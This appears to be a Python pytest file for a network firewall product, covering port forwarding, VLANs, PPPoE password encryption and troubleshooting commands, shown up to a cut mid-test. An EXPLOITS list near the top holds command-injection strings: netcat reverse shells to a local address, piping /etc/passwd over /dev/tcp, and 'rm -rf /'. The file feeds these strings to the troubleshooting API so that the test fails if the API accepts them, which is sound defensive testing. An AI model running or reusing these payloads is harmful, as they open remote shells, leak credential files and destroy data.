import glob
import socket
import unittest
import pytest
import os
import sys
import re
import subprocess
import pprint
import shutil
import time
import copy
import runtests
import json
import fnmatch

from pathlib import Path
from jsonrpc.proxy import JSONRPCException

from tests.common import NGFWTestCase
import runtests.test_registry as test_registry
import runtests.remote_control as remote_control
import runtests.overrides as overrides
from . import global_functions
from . import ipaddr
from uvm import Uvm

import tests.test_ipsec_vpn as test_ipsec_vpn

DHCP_RELAY_ADDRESS=overrides.get("DHCP_RELAY_ADDRESS",default=test_ipsec_vpn.IPSEC_HOST_LAN_IP)

ftp_file_name = ""

default_policy_id = 1
orig_netsettings = None
test_untangle_com_ip = socket.gethostbyname(global_functions.TEST_SERVER_HOST)
run_ftp_inbound_tests = None
wan_ip = None
device_in_office = False
dyndns_resolver = "8.8.8.8"
#office_ftp_client = "10.112.56.23"
office_ftp_client = overrides.get('office_ftp_client')
if office_ftp_client is None:
    ftp_server = "10.112.56.23"
#dyndns_resolver = "resolver1.dyndnsinternetguide.com"
    
# Remote BGP NGFW server
BGP_REMOTE = overrides.get("BGP_REMOTE", default={
        "serverAddress": "192.168.58.115",
        "networks": "192.168.58.0",
        "lan_prefix": "24",
        "adminPassword": "passwd"
})


# Local BGP NGFW server
BGP_LOCAL = overrides.get("BGP_LOCAL", default={
    "serverAddress": "192.168.58.112",
    "networks": "192.168.58.0",
    "lan_prefix": "24",
    "adminPassword": "passwd"
  })

EXPLOITS = [
    "10.2",
    "fake.sitex0x0x0000a@",
    "http://ny@domain>freod$",
    "/tmp/traffic.pcap", 
    "eth97",
    "&nc 192.168.56.129:3333 -e /bin/bash",
    "; nc 192.168.56.129:3333 -e /bin/bash",
    "| nc 192.168.56.129:3333 -e /bin/bash",
    "`nc 192.168.56.129:3333 -e /bin/bash`",
    "$(nc 192.168.56.129:3333 -e /bin/bash)",
    "foo; cat /etc/passwd > /dev/tcp/192.168.56.129/3333",
    "foo && rm -rf /",
]

EXPECTED = {
    "CONNECTIVITY": "Testing DNS",
    "REACHABLE": "ping statistics",
    "DNS": "has address",
    "CONNECTION": "(http) open",
    "PATH": "traceroute to",
    "DOWNLOAD": "saved",
    "TRACE": "tcpdump"
}

def get_iface():
    return global_functions.uvmContext.networkManager().getNetworkSettings()["interfaces"]["list"][0]["symbolicDev"]

def troubleshooting_rpc_error_text(exception):
    rpc_error = getattr(exception, "error", None)
    return json.dumps(rpc_error, sort_keys=True) if rpc_error is not None else str(exception)

def run_exploit_test(command, base_args, key):
    failures = []

    for exploit in EXPLOITS:
        modified = copy.deepcopy(base_args)
        modified[key] = exploit

        try:
            result = global_functions.uvmContext.networkManager().runTroubleshooting(command, modified)
        except JSONRPCException as e:
            expected_error = f"Invalid arguments for troubleshooting command {command}"
            if expected_error not in troubleshooting_rpc_error_text(e):
                failures.append(f"Unexpected RPC error for {command}, key={key}: {e.error}")
            continue
        except Exception as e:
            failures.append(f"Unexpected error type for {command}, key={key}: {e}")
            continue

        if result is None:
            failures.append(f"Invalid input returned null instead of an RPC error for {command}, key={key}")
        else:
            failures.append(f"Exploit succeeded for {command}, key={key}, exploit={exploit}")

    # After looping all exploits, fail once if anything failed
    if failures:
        raise AssertionError("\n".join(failures))



def run_valid_test(command, args):
    exec_result = global_functions.uvmContext.networkManager().runTroubleshooting(command, args)
    time.sleep(3)

    if command not in EXPECTED:
        assert exec_result.getResult() == 0
        return

    # Read all output
    content = ""
    if exec_result:
        buf = ""
        while True:
            out = exec_result.readFromOutput()
            if out is None:
                break
            buf += out
        content = buf

    assert EXPECTED[command] in content, (
        f"Valid output missing expected string for {command}"
    )


def find_files(dir_path, search_string):
    residual_files = []
    for root, dirs, files in os.walk(dir_path):
        for filename in fnmatch.filter(files, search_string):
            residual_files.append(os.path.join(root, filename))
    return residual_files
    
def create_port_forward_triple_condition( conditionType1, value1, conditionType2, value2, conditionType3, value3, destinationIP, destinationPort):
    return {
        "description": "port forward  -> " + str(destinationIP) + ":" + str(destinationPort) + " test",
        "enabled": True,
        "javaClass": "com.untangle.uvm.network.PortForwardRule",
        "conditions": {
            "javaClass": "java.util.LinkedList",
            "list": [
                {
                    "invert": False,
                    "javaClass": "com.untangle.uvm.network.PortForwardRuleCondition",
                    "conditionType": str(conditionType1),
                    "value": str(value1)
                },
                {
                    "invert": False,
                    "javaClass": "com.untangle.uvm.network.PortForwardRuleCondition",
                    "conditionType": str(conditionType2),
                    "value": str(value2)
                },
                {
                    "invert": False,
                    "javaClass": "com.untangle.uvm.network.PortForwardRuleCondition",
                    "conditionType": str(conditionType3),
                    "value": str(value3)
                }
            ]
        },
        "newDestination": destinationIP,
        "newPort": destinationPort,
        "ruleId": 1
    }

def create_filter_rules( conditionType1, value1, conditionType2, value2, blocked ):
    return {
        "bypass": True,
        "description": "test rule " + str(conditionType1) + " " + str(value1) + " " + str(conditionType2) + " " + str(value2),
        "enabled": True,
        "blocked": blocked,
        "javaClass": "com.untangle.uvm.network.FilterRule",
        "conditions": {
            "javaClass": "java.util.LinkedList",
            "list": [
                {
                    "invert": False,
                    "javaClass": "com.untangle.uvm.network.FilterRuleCondition",
                    "conditionType": str(conditionType1),
                    "value": str(value1)
                },
                {
                    "invert": False,
                    "javaClass": "com.untangle.uvm.network.FilterRuleCondition",
                    "conditionType": str(conditionType2),
                    "value": str(value2)
                }
            ]
        },
        "ruleId": 1
    }

def create_invert_filter_rules( conditionType1, value1, conditionType2, value2, blocked ):
    return {
        "bypass": True,
        "description": "test rule " + str(conditionType1) + " " + str(value1) + " " + str(conditionType2) + " " + str(value2),
        "enabled": True,
        "blocked": blocked,
        "javaClass": "com.untangle.uvm.network.FilterRule",
        "conditions": {
            "javaClass": "java.util.LinkedList",
            "list": [
                {
                    "invert": True,
                    "javaClass": "com.untangle.uvm.network.FilterRuleCondition",
                    "conditionType": str(conditionType1),
                    "value": str(value1)
                },
                {
                    "invert": True,
                    "javaClass": "com.untangle.uvm.network.FilterRuleCondition",
                    "conditionType": str(conditionType2),
                    "value": str(value2)
                }
            ]
        },
        "ruleId": 1
    }

def create_bypass_condition_rule( conditionType, value ):
    return {
        "bypass": True,
        "description": "test bypass " + str(conditionType) + " " + str(value),
        "enabled": True,
        "javaClass": "com.untangle.uvm.network.BypassRule",
        "conditions": {
            "javaClass": "java.util.LinkedList",
            "list": [
                {
                    "invert": False,
                    "javaClass": "com.untangle.uvm.network.BypassRuleCondition",
                    "conditionType": str(conditionType),
                    "value": str(value)
                },
                {
                    "invert": False,
                    "javaClass": "com.untangle.uvm.network.BypassRuleCondition",
                    "conditionType": "PROTOCOL",
                    "value": "TCP,UDP"
                }
            ]
        },
        "ruleId": 1
    }

def create_qos_condition_rule( conditionType, value, priority):
    return {
        "description": "test QoS " + str(conditionType) + " " + str(value),
        "enabled": True,
        "javaClass": "com.untangle.uvm.network.QosRule",
        "conditions": {
            "javaClass": "java.util.LinkedList",
            "list": [
                {
                    "invert": False,
                    "javaClass": "com.untangle.uvm.network.QosRuleCondition",
                    "conditionType": str(conditionType),
                    "value": str(value)
                },
                {
                    "invert": False,
                    "javaClass": "com.untangle.uvm.network.QosRuleCondition",
                    "conditionType": "PROTOCOL",
                    "value": "TCP,UDP"
                }
            ]
        },
        "priority": priority,
        "ruleId": 3
    }

def create_single_condition_firewall_rule( conditionType, value, blocked=True, flagged=True ):
    return {
        "javaClass": "com.untangle.app.firewall.FirewallRule",
        "id": 1,
        "enabled": True,
        "description": "Single Condition: " + str(conditionType) + " = " + str(value),
        "flag": flagged,
        "block": blocked,
        "conditions": {
            "javaClass": "java.util.LinkedList",
            "list": [
                {
                    "invert": False,
                    "javaClass": "com.untangle.app.firewall.FirewallRuleCondition",
                    "conditionType": str(conditionType),
                    "value": str(value)
                    }
                ]
            }
        }

def create_route_rule( networkAddr, netmask, gateway):
    return {
        "description": "test route",
        "javaClass": "com.untangle.uvm.network.StaticRoute",
        "network": networkAddr,
        "nextHop": gateway,
        "prefix": netmask,
        "ruleId": 1,
        "toAddr": True,
        "toDev": False
        }

def create_nat_rule( name, conditionType, value, source):
    return {
        "auto": False,
        "description": name,
        "enabled": True,
        "javaClass": "com.untangle.uvm.network.NatRule",
        "conditions": {
            "javaClass": "java.util.LinkedList",
            "list": [
                {
                    "invert": False,
                    "javaClass": "com.untangle.uvm.network.NatRuleCondition",
                    "conditionType": str(conditionType),
                    "value": value
                }
            ]
        },
        "newSource": source,
        "ruleId": 1
    }

def create_dns_rule( networkAddr, name):
    return {
        "address": networkAddr,
        "javaClass": "com.untangle.uvm.network.DnsStaticEntry",
        "name": name
         }

def create_vlan_interface(interfaceId, name, physicalInterface, symInterface, sysInterface, ipV4address):
    return {
            "addressed": True,
            "bridged": False,
            "configType": "ADDRESSED",
            "dhcpEnabled": False,
            "dhcpOptions": {
                "javaClass": "java.util.LinkedList",
                "list": []
            },
            "disabled": False,
            "interfaceId": interfaceId,
            "isVlanInterface": True,
            "isWan": False,
            "javaClass": "com.untangle.uvm.network.InterfaceSettings",
            "name": name,
            "physicalDev": physicalInterface, #"eth1",
            "raEnabled": False,
            "symbolicDev": symInterface, #"eth1.1",
            "systemDev": sysInterface, #"eth1.1",
            "v4Aliases": {
                "javaClass": "java.util.LinkedList",
                "list": []
            },
            "v4ConfigType": "STATIC",
            "v4NatEgressTraffic": False,
            "v4NatIngressTraffic": False,
            "v4PPPoEPassword": "",
            "v4PPPoEUsePeerDns": False,
            "v4PPPoEUsername": "",
            "v4StaticAddress": ipV4address, #"192.168.14.1",
            "v4StaticNetmask": "255.255.255.0",
            "v4StaticPrefix": 24,
            "v6Aliases": {
                "javaClass": "java.util.LinkedList",
                "list": []
            },
            "v6ConfigType": "STATIC",
            "vlanParent": 2,
            "vlanTag": 1,
            "vrrpAliases": {
                "javaClass": "java.util.LinkedList",
                "list": []
            },
            "vrrpEnabled": False
        }

def create_alias(ipAddress,ipNetmask,ipPrefix):
    return {
            "javaClass": "com.untangle.uvm.network.InterfaceSettings$InterfaceAlias",
            "staticAddress": ipAddress,
            "staticNetmask": ipNetmask,
            "staticPrefix": ipPrefix
        }


def get_http_https_ports():
    netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
    return (netsettings['httpPort'], netsettings['httpsPort'])

def set_htp_https_ports(httpPort, httpsPort):
    netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
    netsettings['httpPort'] = httpPort
    netsettings['httpsPort'] = httpsPort
    global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

def set_first_level_rule(newRule,ruleGroup):
    netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
    netsettings[ruleGroup]['list'].insert(0,newRule)
    global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

def append_firewall_rule(app, newRule):
    rules = app.getRules()
    rules["list"].append(newRule)
    app.setRules(rules)

def add_dns_rule(newRule):
    netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
    netsettings['dnsSettings']['staticEntries']['list'].insert(0,newRule)
    global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

def find_used_ip(start_ip):
    # Find an IP that is not currently used.
    loopLimit = 20
    test_ip = ipaddr.IPAddress(start_ip)
    ip_used = True
    while (ip_used and (loopLimit > 0)):
        loopLimit -= 1
        test_ip += 1
        test_ip_result = subprocess.call(["ping","-c","1",str(test_ip)],stdout=subprocess.PIPE,stderr=subprocess.PIPE)
        if test_ip_result != 0:
            ip_used = False

    if ip_used:
        # no unused IP found
        return False
    else:
        return str(test_ip)

def append_vlan(parentInterfaceID):
    netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
    # find the physicalDev of the interface passed in.
    physicalDev = None
    for interface in netsettings['interfaces']['list']:
        if interface['interfaceId'] == parentInterfaceID:
            if interface['configType'] != "ADDRESSED":
                # only use if interface is addressed
                return False
            physicalDev = interface['physicalDev']
            break

    testVLANIP = find_used_ip("1.2.3.4")
    if testVLANIP:
        # no unused IP found
        return False

    # Check thast VLAN ID is not used
    loopLimit = 20
    testVLANID = 100
    vlanIdUsed = True
    while (vlanIdUsed and (loopLimit > 0)):
        testVLANID += 1
        loopLimit -= 1
        vlanIdUsed = False
        testVlanIdDev = physicalDev + "." + str(testVLANID)
        for interface in netsettings['interfaces']['list']:
            if interface['symbolicDev'] == testVlanIdDev:
                # found duplicate VLAN ID
                vlanIdUsed = True
                break

    if vlanIdUsed:
        # no unused VLAN ID found
        return False

    # if valid VLAN interface and IP is available, create a VLAN
    netsettings['interfaces']['list'].append(create_vlan_interface(physicalDev,"network_tests",testVlanIdDev,testVlanIdDev,str(testVLANIP)))
    global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)
    return testVLANIP

def append_aliases():
    ip_found = False
    netsettings = copy.deepcopy(orig_netsettings)
    for i in range(len(netsettings['interfaces']['list'])):
        if netsettings['interfaces']['list'][i]['configType'] == "ADDRESSED":
            if netsettings['interfaces']['list'][i]['v4ConfigType'] == "STATIC":
                test_start_ip =  netsettings['interfaces']['list'][i]['v4StaticAddress']
                ip_found = find_used_ip(test_start_ip)
                break;
            elif netsettings['interfaces']['list'][i]['v4ConfigType'] == "AUTO":
                nicDevice = str(netsettings['interfaces']['list'][i]['symbolicDev'])
                test_start_ip = global_functions.__get_ip_address(nicDevice)
                ip_found = find_used_ip(test_start_ip)
                break;

    if ip_found:
        netsettings['interfaces']['list'][i]['v4Aliases']['list'].append(create_alias(ip_found,
                                                                         netsettings['interfaces']['list'][i]['v4StaticNetmask'],
                                                                         netsettings['interfaces']['list'][i]['v4StaticPrefix']))
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)
    print(("Alias IP: " + ip_found))
    return ip_found

def setup_vrrp_test_interface(settings):
    """Find a suitable interface and configure VRRP on it for testing.
    Mutates the interface entry in settings directly.
    Returns (interface_dict, vrrp_ip_str) or (None, None) if no suitable
    interface is found.
    """
    for interface in settings['interfaces']['list']:
        if interface.get('v4ConfigType') != "STATIC":
            continue
        if interface.get('disabled'):
            continue
        if not interface.get('v4StaticAddress'):
            continue

        try:
            result = subprocess.check_output(
                "ethtool " + interface.get('symbolicDev') +
                " 2>/dev/null | grep 'Link detected:'",
                shell=True, text=True)
            if "yes" not in result:
                continue
        except Exception:
            continue

        interface_ip = interface['v4StaticAddress']
        interface_prefix = interface['v4StaticPrefix']
        interface_net = interface_ip + "/" + str(interface_prefix)

        vrrp_ip = None
        ip = ipaddr.IPAddress(interface_ip)
        ip_step = 1
        loop_counter = 10
        while vrrp_ip is None and loop_counter > 0:
            loop_counter -= 1
            candidate = ip + ip_step
            if candidate in ipaddr.IPv4Network(interface_net):
                if remote_control.run_command("ping -c 1 %s" % str(candidate)) != 0:
                    vrrp_ip = str(candidate)
                    break
            else:
                ip_step = -1
            ip = candidate

        if vrrp_ip is None:
            continue

        interface['vrrpAliases'] = {
            "javaClass": "java.util.LinkedList",
            "list": [{
                "javaClass": "com.untangle.uvm.network.InterfaceSettings$InterfaceAlias",
                "staticAddress": vrrp_ip,
                "staticPrefix": 24
            }]
        }
        interface['vrrpEnabled'] = True
        interface['vrrpId'] = 2
        interface['vrrpPriority'] = 1
        return (interface, vrrp_ip)

    return (None, None)

def nuke_first_level_rule(ruleGroup):
    netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
    netsettings[ruleGroup]['list'][:] = []
    global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

def nuke_dns_rules():
    netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
    netsettings['dnsSettings']['staticEntries']['list'][:] = []
    global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

def verify_snmp_walk():
    snmpwalkResult = remote_control.run_command("test -x /usr/bin/snmpwalk")
    if snmpwalkResult:
        raise unittest.SkipTest("Snmpwalk app needs to be installed on client")

def set_snmp_v3_settings( settings, v3Enabled, v3Username, v3AuthenticationProtocol, v3AuthenticationPassphrase, v3PrivacyProtocol, v3PrivacyPassphrase, v3Required ):
    settings['v3Enabled'] = v3Enabled
    settings['v3Username'] = v3Username
    settings['v3AuthenticationProtocol'] = v3AuthenticationProtocol
    settings['v3AuthenticationPassphrase'] = v3AuthenticationPassphrase
    settings['v3PrivacyProtocol'] = v3PrivacyProtocol
    settings['v3PrivacyPassphrase'] = v3PrivacyPassphrase
    settings['v3Required'] = v3Required

    v1v2command = "snmpwalk -v 2c -c atstest " +  global_functions.get_lan_ip() + " | grep untangle"
    v3command = "snmpwalk -v 3 " + " -u " + v3Username + " -l authNoPriv " + " -a " + v3AuthenticationProtocol + " -A " + v3AuthenticationPassphrase + " -x " + v3PrivacyProtocol
    if v3PrivacyPassphrase != "":
        v3command += " -X " + v3PrivacyPassphrase
    v3command += " " +  global_functions.get_lan_ip() + " | grep untangle"

    print(("v1v2command = " + v1v2command))
    return( v1v2command, v3command )

def try_snmp_command(command):
    result = remote_control.run_command( command )
    if (result == 1):
        # there might be a delay in snmp restarting
        time.sleep(5)
        result = remote_control.run_command( command )
    return result

def build_device_to_mac_address_map(devices=[]):
    """
    For the list of devices (e.g.,eth0, eth1)
    return a dictionary mapping of those names to the current system mac addresses
    """
    device_mac_mapping = {}
    for device_name in devices:
        mac_address_filename=f"/sys/class/net/{device_name}/address"
        if not os.path.isfile(mac_address_filename):
            # Mac address doesn't exit
            raise unittest.SkipTest(f"cannot find {mac_address_filename} for {device_name} ")
        with open(mac_address_filename) as file:
            device_mac_mapping[device_name] = file.readline().strip()

    return device_mac_mapping

def remap_nics(device_candidates, original_device_mac_mapping):
    """
    Perform nic remapping by swapping last two candidate devices
    manually to simulate reboot, then restart networking to force the remapping to occur.
    """
    # What do we have in systemd network directory?
    found_device_links = []
    for filename in glob.glob(f"/etc/systemd/network/*"):
        device = filename[filename.rfind("/")+1:]
        device = device[:device.find(".")]
        found_device_links.append(device)
    assert len(set(found_device_links).intersection(device_candidates)) == len(device_candidates), "found same number of link files matching devices"
    assert len(set(found_device_links).difference(device_candidates)) == 0, "no extra link files found"

    # Simulate a system reboot:
    # 1. Swap last two devices with interface mapper
    command=f"/usr/share/untangle/bin/interface-mapping.sh -r {device_candidates[-1]}={device_candidates[-2]}"
    print(command)
    print(subprocess.call(command, shell=True))

    # 2. Gather this modified system mapping, simulating reboot with kernel picking different mac addresses
    modified_device_mac_mapping = build_device_to_mac_address_map(device_candidates[-2:])
    print(f"modified_device_mac_mapping={modified_device_mac_mapping}")

    # 3. Restart networking
    command="ifdown -a -v --exclude=lo && ifup -a -v --exclude=lo && /usr/bin/systemctl-wait"
    print(command)
    print(subprocess.call(command, shell=True, stderr=subprocess.STDOUT, stdout=subprocess.DEVNULL))

    # Verify original mapping is preserved
    new_device_mac_mapping = build_device_to_mac_address_map(device_candidates[-2:])
    print(f"     new_device_mac_mapping={new_device_mac_mapping}")
    for device in original_device_mac_mapping.keys():
        assert new_device_mac_mapping[device] == original_device_mac_mapping[device], f"{device}: orig and new mac address same"

def get_troubleshooting_output(command=None, arguments={}):
    """
    Troubleshooting commands return an output reader.  Fully read and return the text of output.
    """
    output_reader = None
    try:
        output_reader = global_functions.uvmContext.networkManager().runTroubleshooting(command, arguments)
    except JSONRPCException as e:
        expected_error = f"Invalid arguments for troubleshooting command {command}"
        assert expected_error in troubleshooting_rpc_error_text(e), (
            f"Unexpected RPC error for {command}: {e.error}"
        )
        return "runTroubleshooting returned None (likely blocked or errored)"


    if output_reader is None:
        return "runTroubleshooting returned None (likely blocked or errored)"
    
    all_output = ""
    output = None
    while True:
        time.sleep(.25)
        output = output_reader.readFromOutput()
        if output is None:
            break
        all_output += output

    print("troubleshooting output=")
    print(all_output)

    return all_output

@pytest.mark.network
class NetworkTests(NGFWTestCase):

    not_an_app = True

    @staticmethod
    def module_name():
        return "network"

    @classmethod
    def initial_extra_setup(cls):
        global orig_netsettings, run_ftp_inbound_tests, wan_ip, device_in_office, device_is_pppoe
        if orig_netsettings == None:
            orig_netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        wan_ip = global_functions.uvmContext.networkManager().getFirstWanAddress()
        print(wan_ip)
        device_in_office = global_functions.is_in_office_network(wan_ip)
        device_is_pppoe = global_functions.is_device_pppoe()
        cls.ftpUserName, cls.ftpPassword = global_functions.get_live_account_info("ftp")
        
        if run_ftp_inbound_tests == None:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.connect( ( remote_control.client_ip, 21 ))
                s.close()
                pingResult = subprocess.call(
                    ["nc", "-z", global_functions.ftp_server, "21"],
                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE
                )                
                if pingResult == 0:
                    run_ftp_inbound_tests = True
                else:
                    run_ftp_inbound_tests = False
            except:
                print(("Socket test failed to %s" % remote_control.client_ip))
                run_ftp_inbound_tests = False

    def test_010_client_is_online(self):
        result = remote_control.is_online()
        assert (result == 0)
        
    def test_011_pppoe_complex_password_encrypt_decrypt(self):
        """Verify pppoe connection with complex password"""
        network_manager = global_functions.uvmContext.networkManager()
        system_manager = global_functions.uvmContext.systemManager()
        netsettings = copy.deepcopy(orig_netsettings)

        plain_text_password = "test!1$4@2%5"
        
        # Find a physical interface to base the VLAN on
        physicalDev = None
        for interface in netsettings['interfaces']['list']:
            if interface['configType'] == 'ADDRESSED' and not interface['isVlanInterface']:
                physicalDev = interface['physicalDev']
                break

        if not physicalDev:
            raise unittest.SkipTest("No suitable physical interface found for VLAN")

        # Create a new VLAN ID (e.g., 200) and an IP address for it
        testVLANID = 200
        testVlanIdDev = f"{physicalDev}.{testVLANID}"
        testPPPoEUsername = "testuser"

        # Create a VLAN interface configured for PPPoE with the plain text password
        pppoe_vlan_intf = {
            "addressed": True,
            "bridged": False,
            "configType": "ADDRESSED",
            "dhcpEnabled": False,
            "dhcpOptions": {
                "javaClass": "java.util.LinkedList",
                "list": []
            },
            "disabled": False,
            "interfaceId": -100, # A unique, negative ID for new interfaces
            "isVlanInterface": True,
            "isWan": True, # PPPoE is typically a WAN interface
            "javaClass": "com.untangle.uvm.network.InterfaceSettings",
            "name": f"pppoe_vlan_{testVLANID}",
            "physicalDev": physicalDev,
            "raEnabled": False,
            "symbolicDev": testVlanIdDev,
            "systemDev": testVlanIdDev,
            "uploadBandwidthKbps": 0,
            "v4Aliases": {
                "javaClass": "java.util.LinkedList",
                "list": []
            },
            "v4ConfigType": "PPPOE",
            "v4NatEgressTraffic": False,
            "v4NatIngressTraffic": False,
            "v4PPPoEPassword": plain_text_password, # Pass plain text password to be encrypted by setNetworkSettings
            "v4PPPoEUsePeerDns": True,
            "v4PPPoEUsername": testPPPoEUsername,
            "v4StaticAddress": "", # Not applicable for PPPoE
            "v4StaticNetmask": "", # Not applicable for PPPoE
            "v4StaticPrefix": 0,   # Not applicable for PPPoE
            "v6Aliases": {
                "javaClass": "java.util.LinkedList",
                "list": []
            },
            "v6ConfigType": "STATIC",
            "vlanParent": 2, # Assuming a default parent
            "vlanTag": testVLANID,
            "vrrpAliases": {
                "javaClass": "java.util.LinkedList",
                "list": []
            },
            "vrrpEnabled": False
        }

        # Add the new VLAN interface
        netsettings['interfaces']['list'].append(pppoe_vlan_intf)
        network_manager.setNetworkSettings(netsettings)

        # Verify password in saved settings after setting
        current_netsettings = network_manager.getNetworkSettings()
        print(current_netsettings['interfaces']['list'])
        for interface_entry in current_netsettings['interfaces']['list']:
            if interface_entry.get('name') == "pppoe_vlan_200":
                assert interface_entry.get('v4ConfigType') == 'PPPOE'
                assert interface_entry.get('v4PPPoEUsername') == testPPPoEUsername
                
                # Retrieve the stored (encrypted) password and decrypt it
                # stored_v4pppoe_password = interface_entry.get('v4PPPoEPassword')
                stored_encrypted_password = interface_entry.get('v4PPPoEPasswordEncrypted')
                stored_decrypted_password = system_manager.getDecryptedPassword(stored_encrypted_password)
                # print("stored_v4pppoe_password :"+ stored_v4pppoe_password)
                print("stored_encrypted_password :"+ stored_encrypted_password)
                print("stored_decrypted_password :"+ stored_decrypted_password)
                assert stored_decrypted_password == plain_text_password, "Stored encrypted password could not be decrypted to original"
                break
        
        # Clean up: restore original network settings
        network_manager.setNetworkSettings(orig_netsettings)

    def test_014_add_vlan(self):
        raise unittest.SkipTest("Review changes in test")
        # Add a test static VLAN
        test_vlan_ip = append_vlan(remote_control.interface)
        if test_vlan_ip:
            result = subprocess.call(["ping","-c","1",str(test_vlan_ip)],stdout=subprocess.PIPE,stderr=subprocess.PIPE)
            global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)
            assert(result == 0)
        else:
            # no VLAN was created so skip test
            unittest.SkipTest("No VLAN or IP address available")
            
    def test_015_add_many_vlans(self):
        network_manager = global_functions.uvmContext.networkManager()
        physicalDev = ""
        assigned_intfs = []
        for interface in network_manager.getNetworkSettings()['interfaces']['list']:
            assigned_intfs += [interface['interfaceId']]
            if interface['interfaceId'] == remote_control.interface and interface['configType'] in ['ADDRESSED','BRIDGED']:
                physicalDev = interface['physicalDev']
        for interface in network_manager.getNetworkSettings()['virtualInterfaces']['list']:
            assigned_intfs += [interface['interfaceId']]
        if not physicalDev:
            unittest.SkipTest("No physical device available")

        max_interfaces = 253
        netspace_manager = global_functions.uvmContext.netspaceManager()
        new_ip = netspace_manager.getAvailableAddressSpace("IPv4", 1).split("/")[0]
        new_netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        for id in range(1, max_interfaces):
            # only adding if not used already
            if id not in assigned_intfs:
                testVlanIdDev = physicalDev + "." + str(id)
                # assigning negative numbers to all interfaces we add, like the ui does
                vlan_intf = create_vlan_interface(id * -1, "network_tests_" + str(id), physicalDev, testVlanIdDev, testVlanIdDev, new_ip)
                new_netsettings['interfaces']['list'].append(vlan_intf)
                new_ip = netspace_manager.getAvailableAddressSpace("IPv4", 1).split("/")[0]
        
        network_manager.setNetworkSettings(new_netsettings)
        num_interfaces  = len(network_manager.getNetworkSettings()['interfaces']       ['list'])
        num_interfaces += len(network_manager.getNetworkSettings()['virtualInterfaces']['list'])
        print(num_interfaces)
        assert(num_interfaces == max_interfaces)
        freeId = network_manager.getNextFreeInterfaceId(network_manager.getNetworkSettings())
        print(freeId)
        assert(freeId == -1)
        
        # Re-setting network settings for other tests
        network_manager.setNetworkSettings(orig_netsettings)

    def test_016_add_alias(self):
        # raise unittest.SkipTest("Review changes in test")
        # Add Alias IP
        alias_ip = append_aliases()
        if alias_ip:
            # print("alias_ip <%s>" % AliasIP)
            result = remote_control.run_command("ping -c 1 %s" % alias_ip)
            global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)
            result2 = remote_control.run_command("ping -c 1 %s" % alias_ip)
            assert (result == 0)
            assert (result2 != 0)
        else:
            # No alias IP added so just skip
            unittest.SkipTest("No alias address available")

    # test basic port forward (tcp port 80)
    def test_020_port_forward_80(self):
        # networking might not be ready specially on boxes with DHCP WAN
        timeout = 30
        ping_result = 1
        while (timeout > 0 and ping_result != 0):
            timeout -= 1
            print("Try " + str(timeout))
            ping_result = remote_control.run_command("ping -c 1 %s" % test_untangle_com_ip)
        result = remote_control.run_command("ping -c 1 %s" % test_untangle_com_ip)
        set_first_level_rule(create_port_forward_triple_condition("DST_PORT","80","DST_ADDR","1.2.3.4","PROTOCOL","TCP",test_untangle_com_ip,80),'portForwardRules')
        result = remote_control.run_command(global_functions.build_wget_command(output_file="-", uri="http://1.2.3.4/test/testPage1.html") + " 2>&1 | grep -q text123")
        assert(result == 0)

        events = global_functions.get_events('Network','Port Forwarded Sessions',None,5)
        assert(events != None)
        found = global_functions.check_events( events.get('list'), 5,
                                               "s_server_addr", test_untangle_com_ip,
                                               "c_client_addr", remote_control.client_ip,
                                               "local_addr", remote_control.client_ip,
                                               "remote_addr", test_untangle_com_ip,
                                               "s_server_port", 80)
        assert(found)

    # test basic port forward (tcp port 443)
    def test_021_port_forward_443(self):
        set_first_level_rule(create_port_forward_triple_condition("DST_PORT","443","DST_ADDR","1.2.3.4","PROTOCOL","TCP",test_untangle_com_ip,443),'portForwardRules')
        result = remote_control.run_command(global_functions.build_wget_command(output_file="-", uri="https://1.2.3.4/test/testPage1.html") + " 2>&1 | grep -q text123")
        assert(result == 0)

    # test port forward (changing the port 80 -> 81)
    def test_022_port_forward_new_port(self):
        set_first_level_rule(create_port_forward_triple_condition("DST_PORT","81","DST_ADDR","1.2.3.4","PROTOCOL","TCP",test_untangle_com_ip,80),'portForwardRules')
        result = remote_control.run_command(global_functions.build_wget_command(output_file="-", uri="http://1.2.3.4/test/testPage1.html") + " 2>&1 | grep -q text123")
        assert(result == 0)

    # test port forward using DST_LOCAL condition
    def test_023_port_forward_dst_local(self):
        set_first_level_rule(create_port_forward_triple_condition("DST_PORT","81","DST_LOCAL","true","PROTOCOL","TCP",test_untangle_com_ip,80),'portForwardRules')
        wan_address = global_functions.uvmContext.networkManager().getFirstWanAddress()
        result = remote_control.run_command(global_functions.build_wget_command(output_file="-", uri=f"http://{wan_address}:81/test/testPage1.html") + " 2>&1 | grep -q text123")
        assert(result == 0)

    # test port forward that uses the http port (move http to different port)
    def test_024_port_forward_port_80_local_http_port(self):
        orig_ports = get_http_https_ports()
        set_htp_https_ports( 8080, 4343 )
        set_first_level_rule(create_port_forward_triple_condition("DST_PORT","80","DST_LOCAL","true","PROTOCOL","TCP",test_untangle_com_ip,80),'portForwardRules')
        wan_address = global_functions.uvmContext.networkManager().getFirstWanAddress()
        result = remote_control.run_command(global_functions.build_wget_command(output_file="-", uri=f"http://{wan_address}/test/testPage1.html") + " 2>&1 | grep -q text123")
        set_htp_https_ports( orig_ports[0], orig_ports[1])
        assert(result == 0)

    # test port forward that uses the https port (move https to different port)
    def test_025_port_forward_port_443_local_https_port(self):
        orig_ports = get_http_https_ports()
        set_htp_https_ports( 8080, 4343 )
